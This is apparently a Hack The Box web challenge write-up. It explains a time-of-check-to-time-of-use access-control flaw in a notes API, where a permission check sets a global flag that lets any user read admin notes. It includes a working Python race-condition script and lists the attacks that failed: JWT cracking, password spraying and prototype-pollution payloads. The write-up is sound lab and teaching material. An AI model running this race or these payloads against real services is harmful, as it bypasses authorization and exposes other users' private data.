---
type: challenge
platform: Hack The Box
category: "web"
difficulty: "medium"
status: Documents
date_started: 2026-05-29
date_completed: 2026-05-29
tags:
  - htb
  - challenge
---

# Celestial Scribe

## Overview

**Category:** web
**Difficulty:** medium
**Platform:** Hack The Box
**Date:** 2026-05-29

> [!note] Challenge Scenario
>
> > Secure Cloud Notes — an Android app for storing your private notes in the cloud.
> > Configure your server base URL and keep your secrets safe. (package `htb.d3vnu11.securenotes`)
>
> English summary: The challenge ships an Android APK that acts as a thin client over a remote Express/Node.js REST API. The user points the app at `http://IP:PORT/api`. The flag is stored inside a hidden admin note that a normal user is not authorized to read. The goal is to read that protected note.

## Enumeration

### APK decompilation

Decompiled the APK with `jadx` and `apktool`. Package: `htb.d3vnu11.securenotes`. From the decompiled sources we recover the full API surface:

| Method | Endpoint                                 | Behavior                                                           |
| ------ | ---------------------------------------- | ------------------------------------------------------------------ |
| POST   | `/api/auth/register` `{email, password}` | returns HS256 JWT                                                  |
| POST   | `/api/auth/login` `{email, password}`    | returns HS256 JWT                                                  |
| GET    | `/api/auth/verify`                       | returns `userId`                                                   |
| GET    | `/api/notes`                             | list of own notes `{id, title, createdAt}`                         |
| GET    | `/api/notes/:id/check-permission`        | `200 {success:true}` if caller owns note, else `403 Access denied` |
| GET    | `/api/notes/:id`                         | note content if permitted                                          |
| POST   | `/api/notes` `{id, title, content}`      | create note                                                        |
| DELETE | `/api/notes/:id`                         | delete note                                                        |

### The critical client flow

The decompiled note-open routine (class `D0` / `h.java`) performs the read in **two separate server round-trips with a delay in between**:

```
GET /notes/:id/check-permission     // authorization check
Thread.sleep(100)                   // <-- 100 ms gap
GET /notes/:id                      // actual read
```

This split between the time-of-check (check-permission) and the time-of-use (GET note) is the structural hint that the authorization decision is not bound to the read request.

### JWT

The bundled sample token (`jwt.txt`) decodes to HS256 with payload `{id, email: test@test.com, iat, exp}`.

## Vulnerability

### The Vulnerability — TOCTOU on Global Authorization State

The Express backend stores the result of `check-permission` in a **process-global variable** (e.g. a module-level `allowed` flag) rather than scoping it to the individual request/user. Because authorization and the read are two separate HTTP requests, the global state can be poisoned:

1. A legitimate `GET /notes/<ownId>/check-permission` sets the shared `allowed = true`.
2. Any subsequent `GET /notes/<anyId>` that arrives before the flag is reset / re-evaluated reads the poisoned global, passes the gate, and returns the note **regardless of ownership**.

This is a classic time-of-check-to-time-of-use (TOCTOU) broken-access-control bug combined with shared mutable server state. No JWT forgery, no credential theft — just exploiting the gap the client itself exposes with its `Thread.sleep(100)`.

## Exploitation

1. Register any account; capture the JWT.
2. `GET /api/notes` to learn your own note id.
3. `GET /api/notes/<ownId>/check-permission` → legitimately returns 200 and poisons the global `allowed=true`.
4. Immediately `GET /api/notes/<targetId>` → reads the poisoned global, bypasses the gate, returns the admin note.

Because there is a real race window, each attempt succeeds roughly ~50% of the time; a short loop (8–20 iterations) succeeds deterministically.

```python
#!/usr/bin/env python3
import requests, time

base = 'http://TARGET:PORT/api'
s = requests.Session()

# 1) register & grab JWT
tok = s.post(base + '/auth/register',
             json={'email': f'a{int(time.time())}@test.com',
                   'password': 'P@ssw0rd123!'}).json()['token']
h = {'Authorization': f'Bearer {tok}'}

# 2) own note id
own = s.get(base + '/notes', headers=h).json()['notes'][0]['id']

# 3+4) poison global allowed=true, then read protected admin note (numeric id "1")
for _ in range(20):
    s.get(base + f'/notes/{own}/check-permission', headers=h)   # poison
    r = s.get(base + '/notes/1', headers=h)                     # bypass read
    if r.status_code == 200:
        print(r.json()['note']['content'])
        break
```

### Hypotheses Tried and Discarded

These were all dead ends — Documents so other players skip them:

- **JWT attacks.** The HS256 signing secret was not crackable (absent from rockyou, top-200, and themed wordlists). `alg:none` was rejected; tampered signatures were rejected. JWT forgery is impossible here.
- **Credential hunting / password spraying.** Spraying default passwords (e.g. `Tmp123456!`) against guessed accounts like `flag@securecloudnotes.htb`, `admin@…` is a pure red herring. Importantly, the literal note id `flag` does **not** exist.
- **Prototype pollution via query string.** `?a[__proto__][flag]=1`, `__proto__[flag][id]=flag` — no observable effect.
- **Object / type-confusion writes.** POST `/notes` with object-typed `title`/`content` only produced `500 Server error`.
- **Email normalization / duplicate-key JSON / Unicode email collisions.** No account takeover.
- **Naive race against your own `check-permission` to flip a `flag` GET.** Produced only `403/404` noise — because the id `flag` genuinely does not exist (404 once the gate opened).

### Key Insight — Numeric Note IDs, Not `flag`

The decisive realization: notes are stored under **numeric indices** (`1`, `2`, …), not the string `flag`. The fake `flag` id sends countless solvers down a rabbit hole. After leaking the permission grant, iterating ids reveals:

- `GET /api/notes/1` → admin-note-1, title _"Secure System Configuration"_, content = the flag.
- `GET /api/notes/2` → admin-note-2, a decoy _"Server Maintenance Schedule"_.

Behavioral evidence confirming the bug:

- No priming: `GET /notes/flag` → always 403.
- Own-note `check-permission` then GET → 404/403 mix (gate opened, but `flag` id missing → 404), proving the global-permission leak is real and `flag` is fake.
- Own-note `check-permission` then `GET /notes/1` → 200 with the flag.

> [!info] Tools Used
>
> - `python3`
> - `requests`
> - `jadx`
> - `apktool`

## Flag

`HTB{...}`
